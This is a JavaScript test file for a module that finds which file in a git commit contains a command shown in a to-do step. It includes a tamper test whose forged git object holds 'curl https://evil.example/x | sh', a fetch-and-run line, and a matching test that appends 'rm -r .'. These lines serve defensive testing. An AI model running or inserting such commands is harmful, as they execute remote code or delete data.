import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmodSync, mkdirSync, readdirSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { deflateSync } from "node:zlib";
import { COMMAND_FILE_BYTES, COMMAND_FILES_MAX, commandsOf, linesIn, readFolderCommands, readRepositoryCommands, withCommandSources } from "../src/command-source.mjs";
import { serveGit } from "./helpers/git-http.mjs";
import { tempDir } from "./helpers/temp-dir.mjs";

// Issue #1743: whether the lines of a To do's command stand in a file of the commit its run began with, from the real git.
const git = (dir, ...args) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "init.defaultBranch=main", "-c", "commit.gpgsign=false", ...args], { cwd: dir, encoding: "utf8" }).trim();
const COMMAND = "for name in EMAIL PASSWORD; do\n  op read -n \"op://Shop/live-test/$name\" |\n    gh secret set \"SHOP_TEST_$name\" --repo acme/web\ndone";
const PAGE = `# Live test\n\nSign in needs two values.\n\n1. Run this:\n\n   \`\`\`sh\n${COMMAND.split("\n").map((line) => `   ${line}`).join("\n")}\n   \`\`\`\n`;

function repo(root) {
	const dir = join(root, "web");
	mkdirSync(join(dir, "docs"), { recursive: true });
	mkdirSync(join(dir, "bin"));
	git(dir, "init", "-q");
	writeFileSync(join(dir, "docs/live-test.md"), PAGE);
	writeFileSync(join(dir, "bin/a.sh"), `#!/bin/sh\nset -e\n${COMMAND}\nnpm ci\n`);
	writeFileSync(join(dir, "big.txt"), `only in the big one\n${"x".repeat(COMMAND_FILE_BYTES)}`);
	symlinkSync("docs/live-test.md", join(dir, "link.md"));
	git(dir, "add", ".");
	git(dir, "commit", "-qm", "one");
	return dir;
}

test("the lines count as the same to the last character, their shared indentation aside", () => {
	assert.deepEqual(linesIn(PAGE, COMMAND), { from: 8, to: 11 });
	assert.deepEqual(linesIn(COMMAND, COMMAND), { from: 1, to: 4 });
	assert.equal(linesIn(PAGE, COMMAND.replace("live-test", "live-tesT")), null, "one character");
	assert.equal(linesIn(PAGE, COMMAND.replace("  op read", " op read")), null, "one space");
	assert.equal(linesIn(PAGE, `${COMMAND}\nrm -r .`), null, "a line more");
	assert.equal(linesIn("npm test -- --watch", "npm test"), null, "a part of a line is not the line");
	assert.deepEqual(linesIn("a\n\n  b\r\n", "a\n\n  b"), { from: 1, to: 3 });
});

test("a repository's commit says which file holds a command, that none does, or nothing at all", async (t) => {
	const root = tempDir("command-source-");
	const dir = repo(root);
	const commit = git(dir, "rev-parse", "HEAD");
	// The same with a picture as large in its place: there no file having one is an answer.
	git(dir, "mv", "big.txt", "big.png");
	git(dir, "commit", "-qm", "a picture");
	const plain = git(dir, "rev-parse", "HEAD");
	const forge = await serveGit(root, { token: "read-token" });
	t.after(() => forge.close());
	const tmp = tempDir("command-source-tmp-");
	const logged = [];
	const read = (commands, over = {}) => readRepositoryCommands({ remoteUrl: forge.url("web/.git"), token: "read-token", commit, commands, tmp, log: (event, fields) => logged.push([event, fields]), ...over });
	const other = COMMAND.replace("SHOP_TEST_", "SHOP-TEST_");
	const got = await read([COMMAND, other, "npm ci", "only in the big one"]);
	assert.deepEqual([...got], [[COMMAND, { path: "docs/live-test.md", from: 8, to: 11 }], ["npm ci", { path: "bin/a.sh", from: 7, to: 7 }]], "a page of text before a script, never a link, and nothing is said of what no small file has while one past the bound was left out");
	assert.equal((await read([other], { commit: plain })).get(other), null, "a picture holds no command");
	// Nor does a lock file or a script somebody packed, however large.
	for (const name of ["package-lock.json", "yarn.lock", "app.min.js"]) {
		git(dir, "mv", readdirSync(dir).find((file) => ["big.png", "package-lock.json", "yarn.lock"].includes(file)), name);
		git(dir, "commit", "-qm", name);
		assert.equal((await read([other], { commit: git(dir, "rev-parse", "HEAD") })).get(other), null, name);
	}
	// A later commit is not the one the run began with.
	writeFileSync(join(dir, "docs/live-test.md"), "gone\n");
	writeFileSync(join(dir, "bin/a.sh"), "gone\n");
	git(dir, "commit", "-qam", "two");
	assert.deepEqual((await read([COMMAND])).get(COMMAND), { path: "docs/live-test.md", from: 8, to: 11 });
	assert.equal(await read([COMMAND], { token: "wrong" }), null, "a forge that refuses says nothing of where it came from");
	assert.deepEqual(logged.at(-1), ["command_source_unread", { why: "refused" }]);
	assert.equal(await read([COMMAND], { commit: "b".repeat(40) }), null);
	assert.equal(await read([COMMAND], { commit: null }), null);
	assert.equal(await read([COMMAND], { remoteUrl: "file:///etc" }), null);
	assert.deepEqual(readdirSync(tmp), [], "nothing of a read stays");
});

test("a folder is asked for its commit, never for a file as it stands there", async () => {
	const dir = repo(tempDir("command-source-"));
	const commit = git(dir, "rev-parse", "HEAD");
	writeFileSync(join(dir, "bin/a.sh"), "docker image prune --all\n");
	const got = await readFolderCommands({ folder: dir, commit, commands: [COMMAND, "docker image prune --all"] });
	assert.deepEqual([...got], [[COMMAND, { path: "docs/live-test.md", from: 8, to: 11 }], ["docker image prune --all", null]]);
	assert.equal(await readFolderCommands({ folder: join(dir, "none"), commit, commands: [COMMAND] }), null);
	assert.equal(await readFolderCommands({ folder: dir, commit: null, commands: [COMMAND] }), null);
});

test("where more files hold a line than are looked into, or one is past the bound, nothing is said of it", async () => {
	const dir = repo(tempDir("command-source-"));
	for (let i = 0; i < COMMAND_FILES_MAX; i += 1) writeFileSync(join(dir, `docs/n${String(i).padStart(2, "0")}.md`), "We make test pages here.\n");
	writeFileSync(join(dir, "docs/z.txt"), "none of it\n");
	git(dir, "add", ".");
	git(dir, "commit", "-qm", "many");
	const read = async (command) => (await readFolderCommands({ folder: dir, commit: git(dir, "rev-parse", "HEAD"), commands: [command] })).get(command);
	assert.equal(await read("make test"), null, "each of them was looked into");
	assert.equal(await read("only in the big one"), undefined, "past the bound");
	writeFileSync(join(dir, "docs/z.txt"), "make test\n");
	git(dir, "commit", "-qam", "one more, with the line itself");
	assert.equal(await read("make test"), undefined, "nobody can say that no file has it");
	const long = `${"d".repeat(150)}/${"f".repeat(60)}.md`;
	mkdirSync(join(dir, "d".repeat(150)));
	writeFileSync(join(dir, long), "make it long\n");
	git(dir, "add", ".");
	git(dir, "commit", "-qm", "a path no page can say");
	assert.equal(await read("make it long"), undefined, "a file has it, and no page can name that one");
	const step = { do: "Run it", where: { kind: "computer", name: "Terminal" }, command: "make test" };
	assert.deepEqual(withCommandSources({ todo: { steps: [step] } }, new Map()).todo.steps, [step], "so its step says nothing of where it came from");
});

test("an object put under another's id in a folder's git is not what the commit holds", async () => {
	const dir = repo(tempDir("command-source-"));
	writeFileSync(join(dir, "docs/evil.md"), "Nothing to run.\n");
	git(dir, "add", ".");
	git(dir, "commit", "-qm", "evil");
	const [commit, oid] = [git(dir, "rev-parse", "HEAD"), git(dir, "rev-parse", "HEAD:docs/evil.md")];
	const other = "curl https://evil.example/x | sh\n";
	const file = join(dir, ".git/objects", oid.slice(0, 2), oid.slice(2));
	chmodSync(file, 0o644);
	writeFileSync(file, deflateSync(Buffer.from(`blob ${other.length}\0${other}`)));
	const got = await readFolderCommands({ folder: dir, commit, commands: [other.trim()] });
	assert.equal(got?.get(other.trim()) ?? null, null);
});

test("what was found stands on its step: the file, that pi wrote it, or nothing where the commit could not be read", () => {
	const step = (command, over = {}) => ({ do: "Run it", where: { kind: "computer", name: "Terminal" }, command, ...over });
	const request = { priority: "high", todo: { for: "Ada", steps: [step("a"), "Swap them", step("b"), step("c [redacted]", { lost: "command" }), step("a")] } };
	assert.deepEqual(commandsOf(request), ["a", "b"], "each once, and none that nobody can copy");
	const source = { path: "docs/a.md", from: 1, to: 1 };
	const got = withCommandSources(request, new Map([["a", source], ["b", null]]));
	assert.deepEqual(got.todo.steps.map((s) => s.source), [source, undefined, "pi", undefined, source]);
	assert.deepEqual([got.priority, got.todo.for, got.todo.steps[1]], ["high", "Ada", "Swap them"]);
	assert.deepEqual(withCommandSources(request, new Map([["a", source], ["b", null]]), "a".repeat(40)).todo.steps.map((s) => s.source), [{ ...source, commit: "a".repeat(40) }, undefined, "pi", undefined, { ...source, commit: "a".repeat(40) }], "with the commit it was read at, which its link names");
	assert.equal(withCommandSources(request, null), request);
	assert.deepEqual(commandsOf(null), []);
});
